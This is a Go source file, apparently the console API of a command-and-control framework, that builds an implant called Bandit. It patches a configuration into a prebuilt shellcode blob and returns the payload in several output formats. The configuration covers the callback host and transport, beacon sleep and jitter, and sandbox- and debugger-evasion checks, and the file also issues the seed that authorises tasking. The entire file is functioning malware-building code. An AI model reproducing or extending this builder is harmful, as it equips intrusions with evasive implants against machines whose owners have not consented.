package main

// Bandit build API — the console side of `kitgen bandit generate`.
//
// WHY A SEPARATE FILE AND A SEPARATE TAB. Bandit is not a rascal variant and
// not a shellcode wrapper: it is a different implant with a different authority
// model, a different wire protocol and a different build product. The rascal
// pipeline compiles Go and produces an executable; Bandit has no compile step
// here at all — its position-independent blob is built once by
// `bandit-src/build.sh` and this only PATCHES a configuration into a copy of
// that blob. Mixing the two behind one "build" button is what made the old
// single-pane builder confusing, and it is the thing this split exists to fix.
//
// THE HONEST SHAPE OF THE DEPENDENCY. Without a built blob there is nothing to
// patch, and that is the normal state of a fresh clone: `bandit-src/out/` is
// gitignored on purpose (an unpatched blob is still a loader). So /info reports
// per-target readiness and the exact command that fixes it, and /build fails
// with that same sentence rather than a stack trace.
//
// THE PSK NEVER COMES FROM THE REQUEST. The outbound key is derived from
// $MESH_PSK in the controller's own environment — the same rule `kitgen bandit
// generate` and `kitgen generate --mode staged` follow, so a key cannot be
// smuggled in over HTTP or end up in a proxy log.

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strings"

	"internal/sync-mesh/pkg/bandit"
)

// banditOutDir resolves where build.sh wrote the blobs.
//
// RD_BANDIT_OUT exists because the controller does not necessarily run from the
// repository root — the demo runs it from a container's /, where a relative
// "bandit-src/out" means nothing.
func banditOutDir() string {
	if d := strings.TrimSpace(os.Getenv("RD_BANDIT_OUT")); d != "" {
		return d
	}
	return bandit.DefaultOutDir
}

// banditTargetInfo is one row of the target table the UI renders.
type banditTargetInfo struct {
	OS    string `json:"os"`
	Arch  string `json:"arch"`
	Ready bool   `json:"ready"`
	// Size and CodeSize describe the blob that is actually on disk, so the UI
	// shows the real number rather than the README's.
	Size     int    `json:"size,omitempty"`
	CodeSize int    `json:"codeSize,omitempty"`
	ABI      int    `json:"abi,omitempty"`
	Reason   string `json:"reason,omitempty"`
}

// GET /api/bandit/info — targets with real readiness, the transports, the output
// formats, and the rest-gaps, all from pkg/bandit rather than duplicated in the
// page.
func handleBanditInfo(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	out := banditOutDir()
	abs, _ := filepath.Abs(out)
	targets := make([]banditTargetInfo, 0, len(bandit.Targets()))
	anyReady := false
	for _, t := range bandit.Targets() {
		row := banditTargetInfo{OS: t.OS, Arch: t.Arch}
		m, blob, err := bandit.LoadManifest(out, t)
		switch {
		case err == nil:
			row.Ready, row.Size, row.CodeSize, row.ABI = true, len(blob), m.CfgOffset, m.ABI
			anyReady = true
		default:
			// The message is the operator's next action, not a type name.
			row.Reason = err.Error()
		}
		targets = append(targets, row)
	}

	type kv struct {
		Value int    `json:"value"`
		Label string `json:"label"`
		Note  string `json:"note"`
	}
	json.NewEncoder(w).Encode(map[string]interface{}{
		"targets":  targets,
		"outDir":   abs,
		"ready":    anyReady,
		"buildCmd": "./bandit-src/build.sh",
		"transports": []kv{
			{bandit.TransportHTTP, "http", "WinHTTP on windows; a raw socket on linux. " +
				"The linux HTTP plane carries NO DNS resolver and is PLAINTEXT — the host must be a " +
				"literal IPv4, and the traffic is readable on the wire."},
			{bandit.TransportLocal, "local", "A named pipe on windows, an AF_UNIX socket on linux. " +
				"No network at all: something else has to carry the frames, which is what makes it the " +
				"quiet plane and also what makes it useless on its own."},
		},
		"formats":  bandit.FormatNames(),
		"restGaps": bandit.RestGaps(),
		"pskSet":   strings.TrimSpace(os.Getenv("MESH_PSK")) != "",
		"notes": []string{
			"THERE IS NO COMPILE STEP HERE. The position-independent blob is built once by " +
				"./bandit-src/build.sh; this patches a configuration into a copy of it. That is why the " +
				"pipeline for Bandit is shorter than the rascal's — not because something was left out.",
			"THE OUTBOUND KEY IS DERIVED FROM $MESH_PSK in the controller's own environment and is never " +
				"accepted from this request, so it cannot be smuggled in over HTTP or logged by a proxy.",
			"THE CHAIN SEED AND STATE ARE SHOWN ONCE, HERE. They are the tasking authority: without the " +
				"state the implant cannot be tasked, and anything that holds the seed can task it. They are " +
				"not written to the audit log.",
			"A FRESH AGENT ID AND A FRESH CHAIN PER BUILD, unless a seed is supplied deliberately. Reusing " +
				"one across two implants means a captured task from one can be replayed at the other.",
		},
	})
}

// POST /api/bandit/build — patch a configuration into the built blob and render
// it in the requested format.
func handleBanditBuild(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	fail := func(code int, msg string) {
		w.WriteHeader(code)
		json.NewEncoder(w).Encode(map[string]string{"error": msg})
	}
	if r.Method != http.MethodPost {
		fail(http.StatusMethodNotAllowed, "POST")
		return
	}

	var req struct {
		OS   string `json:"os"`
		Arch string `json:"arch"`

		Transport int    `json:"transport"`
		Host      string `json:"host"`
		Port      int    `json:"port"`
		Path      string `json:"path"`
		Pipe      string `json:"pipe"`

		SleepMS   int  `json:"sleepMs"`
		JitterPct int  `json:"jitterPct"`
		Fallback  bool `json:"fallback"`
		MaxBlank  int  `json:"maxBlank"`

		RequireDomain   bool   `json:"requireDomain"`
		AbortIfDebugged bool   `json:"abortIfDebugged"`
		Hostname        string `json:"hostname"`
		Username        string `json:"username"`
		MinRAMMB        int    `json:"minRamMb"`
		MinCPUs         int    `json:"minCpus"`

		ChainLen  int    `json:"chainLen"`
		ChainSeed string `json:"chainSeed"`

		Format string `json:"format"`
		Name   string `json:"name"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		fail(http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}

	t := bandit.Target{OS: strings.TrimSpace(req.OS), Arch: strings.TrimSpace(req.Arch)}
	if !bandit.ValidTarget(t.OS, t.Arch) {
		fail(http.StatusBadRequest, fmt.Sprintf("bandit: %s/%s is not a Bandit target", t.OS, t.Arch))
		return
	}

	// Same rule as kitgen: the PSK comes from the controller's environment.
	psk := strings.TrimSpace(os.Getenv("MESH_PSK"))
	if psk == "" {
		fail(http.StatusPreconditionFailed, "bandit: $MESH_PSK is not set in the controller's "+
			"environment. The outbound key is derived from it (argon2id + HKDF) and baked in; it is "+
			"never accepted from this request.")
		return
	}

	chainLen := req.ChainLen
	if chainLen <= 0 {
		chainLen = 64
	}
	var (
		chain *bandit.Chain
		err   error
	)
	if s := strings.TrimSpace(req.ChainSeed); s != "" {
		raw, derr := hex.DecodeString(s)
		if derr != nil || len(raw) != 32 {
			fail(http.StatusBadRequest, "bandit: a chain seed must be 64 hex characters")
			return
		}
		var seed [32]byte
		copy(seed[:], raw)
		chain, err = bandit.ChainFromSeed(seed, chainLen, 0)
	} else {
		chain, err = bandit.NewChain(chainLen)
	}
	if err != nil {
		fail(http.StatusBadRequest, err.Error())
		return
	}

	agentID, err := bandit.NewAgentID()
	if err != nil {
		fail(http.StatusInternalServerError, err.Error())
		return
	}

	cfg := &bandit.Config{
		Transport: req.Transport,
		Fallback:  req.Fallback,
		Jitter:    req.JitterPct > 0,
		JitterPct: uint32(req.JitterPct),
		SleepMS:   uint32(req.SleepMS),
		MaxBlank:  uint32(req.MaxBlank),
		Host:      strings.TrimSpace(req.Host),
		Port:      uint16(req.Port),
		Path:      strings.TrimSpace(req.Path),
		Pipe:      strings.TrimSpace(req.Pipe),
		ChainHead: chain.Head(),
		RegKey:    bandit.DeriveRegKey(psk),
		AgentID:   agentID,

		RequireDomain:   req.RequireDomain,
		AbortIfDebugged: req.AbortIfDebugged,
		Hostname:        strings.TrimSpace(req.Hostname),
		Username:        strings.TrimSpace(req.Username),
		MinRAMMB:        uint32(req.MinRAMMB),
		MinCPUs:         uint32(req.MinCPUs),
	}

	art, err := bandit.Generate(banditOutDir(), t, cfg)
	if err != nil {
		// ErrNoBlob is the expected state of a fresh clone, not a bug: say what
		// to run instead of returning a type name.
		if _, ok := err.(bandit.ErrNoBlob); ok {
			fail(http.StatusPreconditionFailed, err.Error()+
				" — build it first: ./bandit-src/build.sh (bandit-src/out/ is gitignored on purpose; "+
				"an unpatched blob is still a loader)")
			return
		}
		fail(http.StatusBadRequest, err.Error())
		return
	}

	format := strings.TrimSpace(req.Format)
	if format == "" {
		format = string(bandit.FormatRaw)
	}
	if !bandit.ValidFormat(format) {
		fail(http.StatusBadRequest, fmt.Sprintf("bandit: %q is not an output format (have: %s)",
			format, strings.Join(bandit.FormatNames(), ", ")))
		return
	}
	name := strings.TrimSpace(req.Name)
	if name == "" {
		name = "bandit"
	}
	rendered, err := bandit.Render(art.Blob, bandit.Format(format), name)
	if err != nil {
		fail(http.StatusBadRequest, err.Error())
		return
	}

	// Audited WITHOUT the chain material: the operator log records that an
	// implant was built and for which plane, never the authority that tasks it.
	iaAudit("bandit.build", fmt.Sprintf("%s/%s transport=%s format=%s",
		t.OS, t.Arch, bandit.TransportName(cfg.Transport), format), len(art.Blob))

	seed := chain.Seed()
	resp := map[string]interface{}{
		"ok":        true,
		"os":        t.OS,
		"arch":      t.Arch,
		"bytes":     len(art.Blob),
		"codeSize":  art.CodeSize,
		"cfgAt":     art.CfgAt,
		"sha256":    art.SHA256,
		"agentId":   hex.EncodeToString(agentID[:]),
		"transport": bandit.TransportName(cfg.Transport),
		"format":    format,
		"restGaps":  bandit.RestGaps(),
		// SHOWN ONCE, HERE. The chain is the tasking authority; it is deliberately
		// not in the audit log, and the UI says so beside it.
		"chainSeed":  hex.EncodeToString(seed[:]),
		"chainState": chain.ChainStateB64(),
		"chainLen":   chain.Len(),
		"maxLost":    bandit.MaxLostTasks,
	}
	// Raw bytes go back as base64 so the browser can save them; every other
	// format is text meant to be read and pasted.
	if bandit.Format(format) == bandit.FormatRaw {
		resp["dataB64"] = base64.StdEncoding.EncodeToString(rendered)
	} else {
		resp["text"] = string(rendered)
	}
	json.NewEncoder(w).Encode(resp)
}
